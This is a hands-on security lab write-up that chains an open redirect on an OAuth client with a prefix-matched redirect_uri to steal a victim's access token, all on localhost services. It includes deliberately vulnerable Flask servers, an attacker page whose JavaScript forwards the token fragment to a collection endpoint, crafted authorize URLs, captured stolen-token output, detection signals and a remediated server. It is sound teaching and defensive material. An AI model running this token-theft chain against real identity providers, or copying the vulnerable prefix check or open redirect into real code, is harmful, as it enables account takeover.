# Lab: Open Redirect to OAuth Theft

Turn a harmless-looking `?next=` parameter into full account takeover by using it as the second hop of an OAuth redirect, so the authorization server hands the victim's access token to a host you control.

> [!warning] Authorized use only
> Run this only against the three disposable services described below, all bound to `127.0.0.1`.
> One of them is an authorization server that mints real bearer tokens; another is an attacker
> collection endpoint that stores them in plain text. Never point any part of this lab at a real
> identity provider, and never register a real client with a redirect URI you found this way.

**Module:** Modern Web and API Attacks · **Target:** self-hosted OAuth triad (`oauth_idp.py`, `oauth_client.py`, `oauth_attacker.py`, written below) · **Difficulty:** Advanced · **Time:** ~70 min · **OWASP:** A01:2021

> [!important] Evidence provenance
> Every request, redirect chain, console line and stolen token in this note was **captured on the
> authoring host**: Python 3.13.14 / Flask 3.1.3 / Werkzeug 3.1.8, driven with `curl` and
> **Google Chrome 151.0.7922.108** in `--headless=new`. The browser step is not optional and cannot
> be replaced by `curl` — the reason why is the entire point of step 4.

---

## Objective

By the end you will hold a bearer token belonging to `carlos@acme.lab`, obtained without ever
touching his credentials, and you will have used it against the resource server to read his profile.
The proof is the attacker service's `/loot` endpoint returning a real `access_token`, followed by
`GET /userinfo` with that token returning `{"email":"carlos@acme.lab", …}`.

Along the way you will see *why* a redirect that "only goes to another page on the same site" is a
critical finding when an OAuth flow is anywhere on that site, and you will measure the exact
difference between what `curl` observes and what a browser does.

---

## Prerequisites

Knowledge:

- The OAuth 2.0 authorization request and its `redirect_uri`, `response_type` and `state` parameters.
- [[OAuth-Redirect-URI-Attacks]] — the class of `redirect_uri` validation failures this lab exploits.
- [[Open-Redirect-Exploitation]] — how to find and rate the redirect on its own.
- [[OAuth-Token-Leakage]] — the sinks a leaked token flows into.
- The difference between a URL's **query** and its **fragment**, and which one the server sees.

Tooling:

- `python3` with Flask. Verified on **Python 3.13.14**, **Flask 3.1.3**.
- `curl` for the server-visible redirect chain.
- **A real browser.** Verified on **Google Chrome 151.0.7922.108**, headless. Firefox works for the
  interactive version; the headless invocation below is Chrome-specific.
- **Burp Suite is not installed on the authoring host.** In a normal engagement you would watch this
  chain in the proxy history and rebuild the authorization request in Repeater. `curl -L -D -` gives
  you the same hop-by-hop view, and the browser gives you the part Burp's Repeater cannot show you
  either — fragment handling is a *user-agent* behaviour, not a wire behaviour.

---

## Environment Setup

### 1. Ports

```bash
ss -tlnp | grep -E ':(5111|5112|5113|5114)\b' || echo 'ports 5111-5114 are free'
mkdir -p ~/labs/awast && cd ~/labs/awast
```

| Port | Service | Role |
| --- | --- | --- |
| 5111 | `oauth_idp.py` | Authorization server + resource server (the vulnerable `redirect_uri` check) |
| 5112 | `oauth_client.py` | The relying party — and the host of the open redirect |
| 5113 | `oauth_attacker.py` | Attacker-controlled collection page |
| 5114 | `oauth_idp_fixed.py` | The remediated authorization server, for re-testing |

### 2. The authorization server

Save as `oauth_idp.py`. It implements the implicit grant and the authorization-code grant, and
validates `redirect_uri` with a **prefix** comparison — the single most common real-world mistake.

```python
#!/usr/bin/env python3
"""Toy OAuth 2.0 authorization server. Authorised lab use only.
The redirect_uri check is a PREFIX match — the flaw this lab exercises."""
import secrets
from urllib.parse import urlencode
from flask import Flask, request, redirect, jsonify

app = Flask(__name__)

CLIENTS = {
    "acme-webmail": {
        # Registered as an origin prefix rather than an exact URI.
        "redirect_prefix": "http://127.0.0.1:5112/",
        "name": "Acme Webmail",
    }
}
SESSION_USER = "carlos@acme.lab"          # pretend the victim is already signed in
TOKENS = {}
CODES = {}

@app.get("/authorize")
def authorize():
    cid  = request.args.get("client_id", "")
    ruri = request.args.get("redirect_uri", "")
    rtyp = request.args.get("response_type", "")
    state = request.args.get("state", "")
    scope = request.args.get("scope", "openid profile email")
    client = CLIENTS.get(cid)
    if not client:
        return jsonify(error="unknown client"), 400
    # VULNERABLE: prefix match. Any path or query on the client's origin passes.
    if not ruri.startswith(client["redirect_prefix"]):
        return jsonify(error="redirect_uri not registered",
                       expected_prefix=client["redirect_prefix"], got=ruri), 400
    if rtyp == "code":
        code = "ac_" + secrets.token_urlsafe(12)
        CODES[code] = {"sub": SESSION_USER, "client_id": cid, "redirect_uri": ruri}
        return redirect("%s?%s" % (ruri, urlencode({"code": code, "state": state})), code=302)
    if rtyp != "token":
        return jsonify(error="only response_type=token and code are implemented"), 400
    tok = "at_" + secrets.token_urlsafe(18)
    TOKENS[tok] = {"sub": SESSION_USER, "scope": scope, "client_id": cid}
    frag = urlencode({"access_token": tok, "token_type": "Bearer",
                      "expires_in": 3600, "scope": scope, "state": state})
    return redirect("%s#%s" % (ruri, frag), code=302)

@app.get("/userinfo")
def userinfo():
    auth = request.headers.get("Authorization", "")
    tok = auth[7:] if auth.lower().startswith("bearer ") else ""
    t = TOKENS.get(tok)
    if not t:
        return jsonify(error="invalid_token"), 401
    return jsonify(sub=t["sub"], email=t["sub"], name="Carlos Montoya",
                   scope=t["scope"], client_id=t["client_id"])

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5111)
```

### 3. The client application, with the open redirect

Save as `oauth_client.py`. `/redirect?next=` is the kind of helper that exists in almost every
codebase — post-login return paths, "continue to", marketing exit links.

```python
#!/usr/bin/env python3
"""OAuth client application with an open redirect. Authorised lab use only."""
from flask import Flask, request, redirect, Response

app = Flask(__name__)
IDP = "http://127.0.0.1:5111"

@app.get("/")
def home():
    return ('<h1>Acme Webmail</h1><a id=signin href="%s/authorize?client_id=acme-webmail'
            '&response_type=token&redirect_uri=http://127.0.0.1:5112/callback&state=xyz'
            '&scope=openid+profile+email">Sign in with Acme ID</a>' % IDP)

@app.get("/callback")
def callback():
    # The token arrives in the fragment, so the server never sees it.
    return Response("""<!doctype html><title>Signing you in</title>
<h1>Signing you in…</h1><pre id=out></pre>
<script>
  const p = new URLSearchParams(location.hash.slice(1));
  document.getElementById('out').textContent =
    'access_token=' + (p.get('access_token') || '(none)');
</script>""", mimetype="text/html")

@app.get("/redirect")
def open_redirect():
    """VULNERABLE: `next` is followed without any origin check."""
    return redirect(request.args.get("next", "/"), code=302)

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5112)
```

### 4. The attacker's page

Save as `oauth_attacker.py`.

```python
#!/usr/bin/env python3
"""Attacker-controlled collection page. Authorised lab use only."""
from flask import Flask, request, Response, jsonify

app = Flask(__name__)
STOLEN = []

@app.get("/steal")
def steal():
    # The fragment never leaves the browser, so JavaScript has to forward it.
    return Response("""<!doctype html><title>Loading…</title>
<script>
  fetch('/collect', {method:'POST', headers:{'Content-Type':'text/plain'},
                     body: location.hash.slice(1)});
</script>Loading…""", mimetype="text/html")

@app.post("/collect")
def collect():
    raw = request.get_data(as_text=True)
    STOLEN.append(raw)
    print("[STOLEN] %s" % raw, flush=True)
    return "", 204

@app.get("/loot")
def loot():
    return jsonify(count=len(STOLEN), entries=STOLEN)

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5113)
```

### 5. Start and verify

```bash
for f in oauth_idp oauth_client oauth_attacker; do
  setsid python3 $f.py > $f.log 2>&1 &
done
sleep 3
curl -s -o /dev/null -w 'client %{http_code}\n' http://127.0.0.1:5112/
curl -s -o /dev/null -w 'idp    %{http_code}\n' http://127.0.0.1:5111/userinfo
```

```text
client 200
idp    401
```

`401` from `/userinfo` is correct — you have no token yet. That is what you are here to change.

---

## Walkthrough

### 1. The honest flow

```http
GET /authorize?client_id=acme-webmail&response_type=token&redirect_uri=http://127.0.0.1:5112/callback&state=xyz HTTP/1.1
Host: 127.0.0.1:5111
```

```bash
curl -s -i "http://127.0.0.1:5111/authorize?client_id=acme-webmail&response_type=token&redirect_uri=http://127.0.0.1:5112/callback&state=xyz" | sed -n '1,4p'
```

```text
HTTP/1.1 302 FOUND
Server: Werkzeug/3.1.8 Python/3.13.14
Date: Thu, 20 Aug 2026 15:35:09 GMT
Content-Type: text/html; charset=utf-8
```

A 302 back to the client's `/callback`, with the token in the fragment.

### 2. Confirm the authorization server does validate something

Point `redirect_uri` straight at the attacker:

```bash
curl -s "http://127.0.0.1:5111/authorize?client_id=acme-webmail&response_type=token&redirect_uri=http://127.0.0.1:5113/steal"
```

```text
{"error":"redirect_uri not registered","expected_prefix":"http://127.0.0.1:5112/","got":"http://127.0.0.1:5113/steal"}
```

Rejected. A tester who stops here writes "redirect_uri is validated" and moves on. The error message
has just told you the validation is a **prefix** — and a prefix is not an allow-list, it is a
namespace. Everything on the client's origin is inside it.

### 3. Find the second hop on the client's origin

You now need any endpoint under `http://127.0.0.1:5112/` that will send the browser somewhere else.
[[Open-Redirect-Exploitation]] lists where these hide; here it is `/redirect?next=`:

```bash
curl -s -i 'http://127.0.0.1:5112/redirect?next=http://127.0.0.1:5113/steal' | grep -iE '^(HTTP/|Location:)'
```

```text
HTTP/1.1 302 FOUND
Location: http://127.0.0.1:5113/steal
```

On its own this is a low-severity finding — phishing pretext, at most. Chained, it is critical.

### 4. Chain them

Put the open redirect *in* the `redirect_uri`. It satisfies the prefix check because it is on the
client's origin, and it forwards the browser onward to you.

```bash
RU='http://127.0.0.1:5112/redirect?next=http://127.0.0.1:5113/steal'
curl -s -o /dev/null -D - -L --max-redirs 5 -G "http://127.0.0.1:5111/authorize" \
  --data-urlencode 'client_id=acme-webmail' --data-urlencode 'response_type=token' \
  --data-urlencode "redirect_uri=$RU" --data-urlencode 'state=xyz' \
  | grep -iE '^(HTTP/|location:)'
```

```text
HTTP/1.1 302 FOUND
Location: http://127.0.0.1:5112/redirect?next=http://127.0.0.1:5113/steal#access_token=at_SVSXHCYGK8zTxXzhC6a5fun9&token_type=Bearer&expires_in=3600&scope=openid+profile+email&state=xyz
HTTP/1.1 302 FOUND
Location: http://127.0.0.1:5113/steal
HTTP/1.1 200 OK
```

Read the second `Location` carefully: **there is no fragment on it.** The authorization server put the
token on hop one, and the client's redirect handler emitted a bare URL for hop two. `curl` therefore
drops the token entirely:

```bash
curl -s -o /dev/null -w '%{url_effective}\n' -L -G "http://127.0.0.1:5111/authorize" \
  --data-urlencode 'client_id=acme-webmail' --data-urlencode 'response_type=token' \
  --data-urlencode 'redirect_uri=http://127.0.0.1:5112/redirect?next=http://127.0.0.1:5113/steal'
```

```text
http://127.0.0.1:5113/steal
```

If you tested this attack only with `curl`, you would conclude it does not work. It does. **RFC 9110
§10.2.2** requires the opposite of what `curl` just did:

> If the Location value provided in a 3xx (Redirection) response does not have a fragment component,
> a user agent MUST process the redirection as if the value inherits the fragment component of the
> URI reference used to generate the target URI (i.e., the redirection inherits the original
> reference's fragment, if any).

The browser re-attaches `#access_token=…` to hop two. That is a mandated user-agent behaviour, and it
is what carries the token across the redirect and onto the attacker's origin.

### 5. Run it in a real browser

```bash
URL="http://127.0.0.1:5111/authorize?client_id=acme-webmail&response_type=token&redirect_uri=http%3A%2F%2F127.0.0.1%3A5112%2Fredirect%3Fnext%3Dhttp%3A%2F%2F127.0.0.1%3A5113%2Fsteal&state=xyz&scope=openid+profile+email"
mkdir -p chrome-prof
google-chrome --headless=new --disable-gpu --no-sandbox --user-data-dir="$PWD/chrome-prof" \
  --virtual-time-budget=8000 --dump-dom "$URL" > /dev/null
curl -s http://127.0.0.1:5113/loot
```

```text
{"count":1,"entries":["access_token=at_nDvgUKFLkdduUHnirOCEcekw&token_type=Bearer&expires_in=3600&scope=openid+profile+email&state=xyz"]}
```

The attacker's server log confirms it:

```text
127.0.0.1 - - [20/Aug/2026 21:05:25] "GET /steal HTTP/1.1" 200 -
[STOLEN] access_token=at_nDvgUKFLkdduUHnirOCEcekw&token_type=Bearer&expires_in=3600&scope=openid+profile+email&state=xyz
127.0.0.1 - - [20/Aug/2026 21:05:25] "POST /collect HTTP/1.1" 204 -
```

### 6. Use the token

```http
GET /userinfo HTTP/1.1
Host: 127.0.0.1:5111
Authorization: Bearer at_nDvgUKFLkdduUHnirOCEcekw
```

```bash
TOK=at_nDvgUKFLkdduUHnirOCEcekw
curl -s -H "Authorization: Bearer $TOK" http://127.0.0.1:5111/userinfo
```

```text
{"client_id":"acme-webmail","email":"carlos@acme.lab","name":"Carlos Montoya","scope":"openid profile email","sub":"carlos@acme.lab"}
```

That is the finding. One click on a link you send, and you are the victim at the resource server for
the token's lifetime.

### 7. The authorization-code variant

The implicit grant is deprecated by **RFC 9700 (BCP 240)**, so most modern targets use
`response_type=code`. The same chain leaks the code, and this time even `curl` follows it — because a
code travels in the **query**, not the fragment:

```bash
curl -s -o /dev/null -D - -L -G "http://127.0.0.1:5111/authorize" \
  --data-urlencode 'client_id=acme-webmail' --data-urlencode 'response_type=code' \
  --data-urlencode 'redirect_uri=http://127.0.0.1:5112/redirect?next=http://127.0.0.1:5113/steal' \
  --data-urlencode 'state=xyz' | grep -iE '^(HTTP/|location:)'
```

```text
HTTP/1.1 302 FOUND
Location: http://127.0.0.1:5112/redirect?next=http://127.0.0.1:5113/steal?code=ac_McwYaNWoEQZ07m5g&state=xyz
HTTP/1.1 302 FOUND
Location: http://127.0.0.1:5113/steal?code=ac_McwYaNWoEQZ07m5g
HTTP/1.1 200 OK
```

Note the accidental detail in hop one: the authorization server appended `?code=…` to a `redirect_uri`
that already had a query string, producing a second `?`. Werkzeug's redirect handler treated
everything after `next=` as the destination, so the code rode along into the attacker's URL. Real
parsers differ here — always look at the actual `Location`, not at what you expect it to be.

Redeeming that code needs the client secret (or the PKCE verifier), so on a **confidential** client
this is one step short of takeover. It is still critical: the code plus a leaked or guessable secret,
a public client with no PKCE, or a client that accepts the code from any origin all close the gap.
[[OAuth-State-CSRF-and-Account-Linking]] covers the variant where the attacker feeds *their* code to
the victim instead.

### 8. Why it worked

Three ordinary decisions, none wrong on its own:

| Decision | Where | Consequence |
| --- | --- | --- |
| `redirect_uri` validated with `startswith()` | authorization server | The whole client origin becomes a valid callback |
| `/redirect?next=` follows any absolute URL | client application | The client origin can forward to anywhere |
| The token rides in the URL | protocol choice (implicit grant) | Whatever the URL reaches, reaches the token |

Remove any one and the chain breaks. That is the reportable insight: an open redirect is not a
standalone bug to be rated in isolation — it is a **capability** that upgrades whatever else lives on
the same origin.

---

## Expected Result

> [!success] Proof of exploitation
> Chrome 151.0.7922.108 followed a single crafted `/authorize` URL through the client's open redirect
> onto the attacker's origin, where `location.hash` still contained the token — because RFC 9110
> §10.2.2 requires the user agent to re-attach a fragment that the second `Location` header did not
> carry. `GET /loot` on the attacker service returned
> `access_token=at_nDvgUKFLkdduUHnirOCEcekw&token_type=Bearer&expires_in=3600&scope=openid+profile+email&state=xyz`,
> and `GET /userinfo` with `Authorization: Bearer at_nDvgUKFLkdduUHnirOCEcekw` returned
> `{"email":"carlos@acme.lab","name":"Carlos Montoya", …}`. The same request issued with `curl -L`
> ended at `http://127.0.0.1:5113/steal` with **no** fragment, proving the attack is browser-dependent
> and that a `curl`-only test produces a false negative.

---

## Detection

| Source | Signal |
| --- | --- |
| Authorization-server logs | `/authorize` requests whose `redirect_uri` differs from the exact registered string — even when it passes a prefix check. Log the submitted value, not just the client id. |
| Authorization-server logs | A `redirect_uri` containing a nested absolute URL: a second `http://`/`https://`, or an encoded `%3A%2F%2F`, after the first. One regex catches most chains. |
| Client access log | Hits to the redirect helper whose `next` points off-origin, especially with an OAuth-shaped `Referer`. |
| Client access log | `GET /redirect` immediately preceded by no `/callback` — the flow started but the callback was never reached. |
| Token telemetry | A token issued to client `acme-webmail` first *presented* from an IP, ASN or `User-Agent` that never completed the authorization request. |
| Identity-provider consent records | An authorization grant for a client whose callback the user has never visited. Correlate "grant issued" against "callback fetched from our own origin"; in the captured run the client's `/callback` was never requested at all. |

What a defender would **not** see:

- **The fragment never appears in any server log, anywhere.** Not at the authorization server, not at
  the client, not at the attacker's web server until JavaScript forwards it. A log-only investigation
  cannot recover which token leaked; it can only show which authorization request was crafted.
- A correct `state` value. The attacker relays the victim's own flow, so `state` matches and any
  CSRF check passes. `state` is not a defence against this.
- Anything anomalous in the *victim's* browser. The flow completes, and on a real target the final
  page can be made to look like a normal post-login screen.

The one detection that survives all of the above is asserting the exact registered `redirect_uri`
string at issue time and alerting on any deviation — which is the same code change as the fix.

---

## Remediation

Save as `oauth_idp_fixed.py` and run on port 5114:

```python
#!/usr/bin/env python3
"""Fixed authorization server: exact-match redirect_uri, code flow with PKCE.
Authorised lab use only."""
import base64, hashlib, secrets
from urllib.parse import urlencode
from flask import Flask, request, redirect, jsonify

app = Flask(__name__)
CLIENTS = {"acme-webmail": {
    # A finite set of complete, exactly-compared URIs. No prefixes, no wildcards.
    "redirect_uris": {"http://127.0.0.1:5112/callback"},
}}
CODES, TOKENS = {}, {}
SESSION_USER = "carlos@acme.lab"

@app.get("/authorize")
def authorize():
    cid, ruri = request.args.get("client_id", ""), request.args.get("redirect_uri", "")
    client = CLIENTS.get(cid)
    if not client:
        return jsonify(error="unknown client"), 400
    if ruri not in client["redirect_uris"]:                       # exact string comparison
        return jsonify(error="invalid_request", detail="redirect_uri does not match a registered value",
                       registered=sorted(client["redirect_uris"]), got=ruri), 400
    if request.args.get("response_type") != "code":               # implicit grant removed
        return jsonify(error="unsupported_response_type",
                       detail="response_type=token is not supported; use code with PKCE"), 400
    challenge = request.args.get("code_challenge", "")
    if request.args.get("code_challenge_method") != "S256" or not challenge:
        return jsonify(error="invalid_request", detail="PKCE S256 is required"), 400
    code = "ac_" + secrets.token_urlsafe(12)
    CODES[code] = {"sub": SESSION_USER, "client_id": cid, "redirect_uri": ruri, "cc": challenge}
    return redirect("%s?%s" % (ruri, urlencode({"code": code,
                                                "state": request.args.get("state", "")})), 302)

@app.post("/token")
def token():
    code = request.form.get("code", "")
    rec = CODES.pop(code, None)                                    # single use
    if not rec:
        return jsonify(error="invalid_grant"), 400
    if request.form.get("redirect_uri") != rec["redirect_uri"]:    # must match the authorize call
        return jsonify(error="invalid_grant", detail="redirect_uri mismatch"), 400
    verifier = request.form.get("code_verifier", "").encode()
    digest = base64.urlsafe_b64encode(hashlib.sha256(verifier).digest()).rstrip(b"=").decode()
    if digest != rec["cc"]:
        return jsonify(error="invalid_grant", detail="PKCE verification failed"), 400
    tok = "at_" + secrets.token_urlsafe(18)
    TOKENS[tok] = rec
    return jsonify(access_token=tok, token_type="Bearer", expires_in=3600)

if __name__ == "__main__":
    app.run(host="127.0.0.1", port=5114)
```

Re-test both attacks:

```bash
setsid python3 oauth_idp_fixed.py > oauth_idp_fixed.log 2>&1 &
sleep 3
curl -s -G "http://127.0.0.1:5114/authorize" --data-urlencode 'client_id=acme-webmail' \
  --data-urlencode 'response_type=code' \
  --data-urlencode 'redirect_uri=http://127.0.0.1:5112/redirect?next=http://127.0.0.1:5113/steal' \
  --data-urlencode 'code_challenge_method=S256' --data-urlencode 'code_challenge=abc'
curl -s -G "http://127.0.0.1:5114/authorize" --data-urlencode 'client_id=acme-webmail' \
  --data-urlencode 'response_type=token' --data-urlencode 'redirect_uri=http://127.0.0.1:5112/callback'
```

```text
{"detail":"redirect_uri does not match a registered value","error":"invalid_request","got":"http://127.0.0.1:5112/redirect?next=http://127.0.0.1:5113/steal","registered":["http://127.0.0.1:5112/callback"]}
{"detail":"response_type=token is not supported; use code with PKCE","error":"unsupported_response_type"}
```

Controls in priority order:

1. **Compare `redirect_uri` as a complete string against a registered set.** No prefixes, no
   wildcards, no "same origin is fine", no path-suffix matching. RFC 9700 §2.1 requires exact string
   matching (the sole exception being variable port numbers on `localhost` URIs for native apps), and
   it is the only control that holds regardless of what else lives on the client's origin.
2. **Retire the implicit grant.** `response_type=token` puts a credential in a URL, and URLs leak
   through redirects, `Referer`, history, logs and shoulders. Use the authorization-code flow.
3. **Require PKCE (RFC 7636) with `S256` on every client, public and confidential.** A leaked code is
   then useless without the verifier that never left the legitimate client.
4. **Bind the code to the `redirect_uri`** and require the same value again at the token endpoint, as
   the fixed `/token` does — this defeats code substitution.
5. **Fix the open redirect anyway.** On the client, resolve `next` with `new URL(next, origin)` and
   reject anything whose `origin` differs, or accept only a path beginning with a single `/`. See
   [[Unvalidated-Redirects-and-Forwards]] for the parsing traps (`//evil.example`, `/\evil.example`,
   `https:evil.example`).
6. **Short token and code lifetimes, one-time codes, and sender-constrained tokens** (DPoP or mTLS)
   so a stolen bearer is not a bearer for long.

The tempting-but-wrong fix is to allow-list the client's *origin* — "it can only redirect to our own
site, so it is safe". That is exactly the assumption this lab breaks. The second-most-tempting wrong
fix is denying `redirect_uri` values that contain `http` twice; `//127.0.0.1:5113/steal`,
`%2F%2F127.0.0.1`, and a redirect helper that takes a base64 parameter all walk straight past it.

---

## Cleanup

```bash
for p in oauth_idp.py oauth_idp_fixed.py oauth_client.py oauth_attacker.py; do pgrep -f "$p" | xargs -r kill; done
rm -rf ~/labs/awast/chrome-prof
rm -f ~/labs/awast/oauth_*.log
```

> [!warning] `/loot` holds live bearer tokens
> The attacker service keeps them in memory only, so stopping the process is enough — but if you
> redirected its output to a file, that file is a credential store. Delete it, and clear the shell
> history lines containing `at_…`.

Also remove the Chrome profile directory: `--user-data-dir` retains history containing the full
authorization URL, fragment included.

---

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `/loot` returns `{"count":0,…}` | The browser step did not run, or ran too briefly | Increase `--virtual-time-budget`; confirm `GET /steal` appears in `oauth_attacker.log` |
| `curl -L` ends with no token | Expected — `curl` does not implement RFC 9110 §10.2.2 fragment inheritance | Use the browser; this is step 4's lesson, not a bug |
| Chrome exits immediately with a profile error | A stale `SingletonLock` in the profile directory | `rm -rf chrome-prof` and re-run |
| `--no-sandbox` refused or unsafe in your environment | Running as an unprivileged user with a working sandbox | Drop the flag; it is only needed in containers |
| `{"error":"redirect_uri not registered"}` for the chained URI | You did not URL-encode the nested URL, so the outer query was truncated | Use `--data-urlencode`, or percent-encode `:` `/` `?` `=` in the nested value |
| `/userinfo` returns `invalid_token` | You copied a token from a previous run; `TOKENS` is in-memory and resets on restart | Re-run steps 5 and 6 without restarting the IdP |

---

## References

- IETF **RFC 6749**, *The OAuth 2.0 Authorization Framework* — §3.1.2 (redirection endpoint) and §10.6 (authorization code redirection URI manipulation). <https://www.rfc-editor.org/rfc/rfc6749>
- IETF **RFC 9700 (BCP 240)**, *Best Current Practice for OAuth 2.0 Security*, 2025 — the exact-matching requirement and the retirement of the implicit grant. <https://www.rfc-editor.org/rfc/rfc9700>
- IETF **RFC 7636**, *Proof Key for Code Exchange by OAuth Public Clients*. <https://www.rfc-editor.org/rfc/rfc7636>
- IETF **RFC 9110**, *HTTP Semantics*, §10.2.2 "Location" — the fragment-inheritance requirement quoted in step 4. <https://www.rfc-editor.org/rfc/rfc9110.html#section-10.2.2>
- IETF **RFC 6819**, *OAuth 2.0 Threat Model and Security Considerations* — §4.4.1.7 covers the open-redirect chain directly. <https://www.rfc-editor.org/rfc/rfc6819>
- **CWE-601**, *URL Redirection to Untrusted Site ('Open Redirect')*. <https://cwe.mitre.org/data/definitions/601.html>
- OWASP *Unvalidated Redirects and Forwards Cheat Sheet*. <https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html>
- MDN, *Redirections in HTTP* — user-agent behaviour on 3xx. <https://developer.mozilla.org/en-US/docs/Web/HTTP/Redirections>

---

## Related

- [[OAuth-Redirect-URI-Attacks]] — the full taxonomy of `redirect_uri` validation failures, of which prefix matching is one.
- [[Open-Redirect-Exploitation]] — how to find the second hop, and the parser tricks that defeat naive `next=` validation.
- [[Unvalidated-Redirects-and-Forwards]] — the defensive view of the same primitive.
- [[OAuth-Token-Leakage]] — every other channel a token in a URL escapes through, once it exists.
- [[OAuth-State-CSRF-and-Account-Linking]] — the inverse attack, where the attacker's code is forced into the victim's session.
- [[OAuth-SAML-and-SSO-Attacks]] — the module hub for federated identity testing.
- [[Practical-Labs/Lab-JWT-Algorithm-Confusion|Lab: JWT Algorithm Confusion]] — what to do with the token once you hold one that you can also forge.
- [[Practical-Labs/Lab-Template|Lab Template]] — the scaffold this lab follows.
